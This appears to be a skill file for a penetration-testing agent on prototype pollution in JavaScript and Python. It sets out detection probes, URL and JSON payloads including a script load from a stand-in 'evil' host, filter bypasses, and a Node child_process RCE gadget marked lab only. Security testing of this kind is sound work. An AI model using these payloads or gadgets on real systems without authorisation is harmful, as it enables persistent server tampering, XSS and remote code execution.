---
name: prototype-pollution
description: "Prototype pollution testing (client & server JS). Use when JSON/query/URL input can set __proto__ or constructor.prototype keys and reach a merge/parse sink."
metadata:
  user-invocable: "true"
---

# Prototype Pollution

## Shortcut
Inject `__proto__[x]=y` (URL/query, CSPP) or `{"__proto__":{"x":"y"}}` (JSON body, SSPP) and check whether a fresh object now has `x`. Client-side -> hunt a gadget that turns a polluted property into DOM XSS. Server-side (Node) -> the error probe below first, then a gadget (EJS/child_process spawn options) for RCE.

## Detection
- Client: in console after the payload, `({}).x` returns your value = polluted. Then look for a sink using that prop.
- Server (Express):
  1. Send broken JSON and note the status (400). 2. Send `{"__proto__":{"status":510}}`. 3. The broken JSON again: 510 now.
  It changes only ERROR answers, and only codes 400-599. Older Express (before 4.17.4): `{"__proto__":{"json spaces":10}}` indents every JSON answer.
- **Harm: on a server it stays for everybody until the process restarts, and you can't undo it.** On a real program one harmless property, once. Ask them before any gadget. No `isAdmin`, no `outputFunctionName`.

## Payloads
Client-side (URL/query):
```
?__proto__[x]=y
#__proto__[src]=//evil/x.js&__proto__[onerror]=...
?constructor[prototype][x]=y
?__proto__.x=y
```
Server-side (JSON):
```json
{"__proto__":{"evilProp":"val"}}
{"constructor":{"prototype":{"evilProp":"val"}}}
```
SSPP -> RCE gadget (Node spawn options), lab only. Tested: works on Node 14, on 16 only for a call with options (execSync(cmd, {...})), not on 18 or newer:
```json
{"__proto__":{"shell":"node","argv0":"console.log(require('child_process').execSync('id').toString())//","NODE_OPTIONS":"--require /proc/self/cmdline"}}
```
EJS gadget: pollute `outputFunctionName`/`escapeFunction` to inject JS into the compiled template (old versions; EJS 3.1.10 refuses it). Lab only.

## Bypasses
- `__proto__` key filtered -> use `constructor.prototype`, or `__pro__proto__to__` if the word is removed once.
- Merge only on nested objects -> deep payload `{"a":{"__proto__":{...}}}`.

## Escalation & Impact
- CSPP -> DOM XSS (via a sink gadget) -> session theft/ATO. SSPP -> RCE (gadget), auth bypass.

## Proof
- Client: `alert(document.domain)` through a real gadget, from a link (osm: prove_xss).
- Server: the three steps above, 400 before and 510 after. In a lab also `id` through a gadget.

## Do not report
- A property on your own object only: a new `{}` must have it.
- Client side without a gadget: a lead. A 500 after `__proto__`: the key may just be refused.

## Tools
- [server-side-prototype-pollution (Burp)](https://github.com/portswigger/server-side-prototype-pollution), [ppmap/PPScan](https://github.com/msrkp/PPScan), gadget lists: [client-side](https://github.com/BlackFan/client-side-prototype-pollution), [server-side](https://github.com/yuske/server-side-prototype-pollution).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution
- https://portswigger.net/web-security/prototype-pollution

## Also: Python
- "Class pollution": a merge or a "set a.b.c" on objects, such as pydash.set_ or setattr in a loop: __class__.__init__.__globals__ leads to the module's settings and SECRET_KEY. It changes the running process until it
  is restarted: lab, or ask. django-unicorn: CVE-2025-24370, 0.62.0.
